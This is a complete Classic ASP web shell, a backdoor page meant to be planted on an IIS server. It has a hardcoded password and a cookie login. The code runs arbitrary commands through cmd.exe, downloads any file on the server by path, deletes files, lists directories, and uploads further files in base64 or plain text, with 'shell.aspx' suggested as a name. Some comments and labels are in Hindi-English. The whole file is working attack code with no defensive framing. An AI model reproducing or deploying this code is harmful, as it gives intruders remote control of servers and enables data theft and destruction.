<%@ Language=VBScript %>
<%
Const PASSWORD = "123"
Dim output : output = ""

' ===================== LOGOUT =====================
If Request("logout") = "1" Then
    Response.Cookies("auth") = ""
    Response.Cookies("auth").Expires = DateAdd("d", -1, Now)
    Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    Response.End
End If

' ===================== AUTHENTICATION =====================
Dim auth
auth = Request.Cookies("auth")
If auth <> PASSWORD Then
    Response.Write "<form method='post'><input type='password' name='auth'/><input type='submit' value='Login'/></form>"
    If Request.Form("auth") = PASSWORD Then
        Response.Cookies("auth") = PASSWORD
        Response.Cookies("auth").Expires = DateAdd("d", 7, Now)
        Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    End If
    Response.End
End If

' ===================== VARIABLES =====================
Dim path, cmd, download, del, action
path = Trim(Request("path"))
If path = "" Then path = Server.MapPath(".")
cmd = Request("cmd")
download = Request("download")
del = Request("delete")
action = Request("action")

Dim fso
Set fso = Server.CreateObject("Scripting.FileSystemObject")

' ===================== DELETE FILE =====================
If del <> "" Then
    On Error Resume Next
    Dim fileToDel : fileToDel = path & "\" & del
    If fso.FileExists(fileToDel) Then
        fso.DeleteFile fileToDel
        output = "File deleted: " & del
    Else
        output = "File not found: " & del
    End If
    If Err.Number <> 0 Then output = "Delete Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== COMMAND EXECUTION =====================
If cmd <> "" Then
    On Error Resume Next
    Dim WShell, exec
    Set WShell = Server.CreateObject("WScript.Shell")
    Set exec = WShell.Exec("cmd.exe /c " & cmd)
    output = exec.StdOut.ReadAll & exec.StdErr.ReadAll
    If Err.Number <> 0 Then output = "Cmd Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== DOWNLOAD =====================
If download <> "" Then
    Dim stream
    Set stream = Server.CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.LoadFromFile download
    Response.ContentType = "application/octet-stream"
    Response.AddHeader "Content-Disposition", "attachment; filename=" & Mid(download, InStrRev(download,"\")+1)
    Response.BinaryWrite stream.Read
    stream.Close
    Set stream = Nothing
    Response.End
End If

' ===================== UPLOAD (Current Folder mein save) =====================
If action = "upload" Then
    On Error Resume Next
    Dim upFileName, upMode, upData
    upFileName = Trim(Request("upload_name"))
    upMode = LCase(Trim(Request("upload_mode")))
    upData = Request("upload_data")
    
    If upFileName <> "" And upData <> "" Then
        ' Clean filename
        upFileName = Replace(upFileName, "/", "")
        upFileName = Replace(upFileName, "\", "")
        upFileName = Replace(upFileName, "..", "")
        
        Dim outPath
        outPath = path & "\" & upFileName          ' ← Current folder mein save
        
        Dim ado
        Set ado = Server.CreateObject("ADODB.Stream")
        ado.Type = 1 ' Binary
        ado.Open
        
        If upMode = "base64" Then
            ado.Write DecodeBase64(upData)
        Else
            ' Plain text mode
            Dim textStream
            Set textStream = Server.CreateObject("ADODB.Stream")
            textStream.Type = 2
            textStream.Charset = "utf-8"
            textStream.Open
            textStream.WriteText upData
            textStream.Position = 0
            textStream.Type = 1
            ado.Write textStream.Read
            textStream.Close
            Set textStream = Nothing
        End If
        
        ado.SaveToFile outPath, 2
        ado.Close
        Set ado = Nothing
        
        If Err.Number = 0 Then
            output = "Upload successful → " & outPath
        Else
            output = "Upload Error: " & Err.Description
        End If
    Else
        output = "Filename or data missing"
    End If
    On Error GoTo 0
End If

Function DecodeBase64(b64)
    Dim xml, node
    Set xml = Server.CreateObject("MSXML2.DOMDocument.3.0")
    Set node = xml.createElement("b64")
    node.DataType = "bin.base64"
    node.Text = b64
    DecodeBase64 = node.nodeTypedValue
End Function
%>
<html>
<head>
    <title>Classic ASP Web Shell</title>
    <style>
        body{font-family:monospace; background:#111; color:#0f0; padding:15px;}
        input, select, textarea { background:#222; color:#0f0; border:1px solid #0f0; padding:4px; }
        a { color:#0ff; }
        pre { background:#000; padding:10px; border:1px solid #333; }
        .box { border:1px solid #0f0; padding:12px; margin:10px 0; }
    </style>
</head>
<body>
    <h2>Classic ASP Web Shell 
        <a href="?logout=1" style="float:right; color:red; font-size:14px;">[Logout]</a>
    </h2>

    <form method="get">
        Path: <input type="text" name="path" value="<%=Server.HTMLEncode(path)%>" style="width:500px"/>
        <input type="submit" value="Browse"/>
    </form>

    <form method="get">
        Command: <input type="text" name="cmd" style="width:500px"/>
        <input type="submit" value="Run"/>
    </form>

    <hr>

    <!-- Uploader -->
    <div class="box">
        <h3>Uploader (Current Folder mein save hoga)</h3>
        <form method="post">
            <input type="hidden" name="action" value="upload">
            <input type="hidden" name="path" value="<%=Server.HTMLEncode(path)%>">
            
            File Name: <input type="text" name="upload_name" placeholder="shell.aspx" style="width:250px"><br><br>
            
            Mode: 
            <select name="upload_mode">
                <option value="base64">Base64 (binary files ke liye)</option>
                <option value="plain">Plain Text</option>
            </select><br><br>
            
            Data:<br>
            <textarea name="upload_data" rows="8" cols="70" placeholder="Base64 ya plain text yahan paste karo..."></textarea><br><br>
            
            <input type="submit" value="Upload to Current Folder">
        </form>
    </div>

    <hr>
    <pre><%=Server.HTMLEncode(output)%></pre>
    
    <%= ListFiles(path) %>
</body>
</html>
<%
Function ListFiles(p)
    Dim html : html = "<h3>Index of " & Server.HTMLEncode(p) & "</h3><ul>"
    Dim folder, item
   
    On Error Resume Next
    If fso.FolderExists(p) Then
        Set folder = fso.GetFolder(p)
       
        For Each item In folder.SubFolders
            html = html & "<li><a href='?path=" & Server.URLEncode(item.Path) & "'><b>[" & Server.HTMLEncode(item.Name) & "]</b></a></li>"
        Next
       
        For Each item In folder.Files
            html = html & "<li>" & Server.HTMLEncode(item.Name) & " (" & item.Size & " bytes) - " & _
                         "<a href='?download=" & Server.URLEncode(item.Path) & "'>[Download]</a> | " & _
                         "<a href='?delete=" & Server.URLEncode(item.Name) & "&path=" & Server.URLEncode(p) & "'>[Delete]</a></li>"
        Next
    Else
        html = html & "<li style='color:red'>Path not found!</li>"
    End If
   
    html = html & "</ul>"
    ListFiles = html
    On Error GoTo 0
End Function
%>
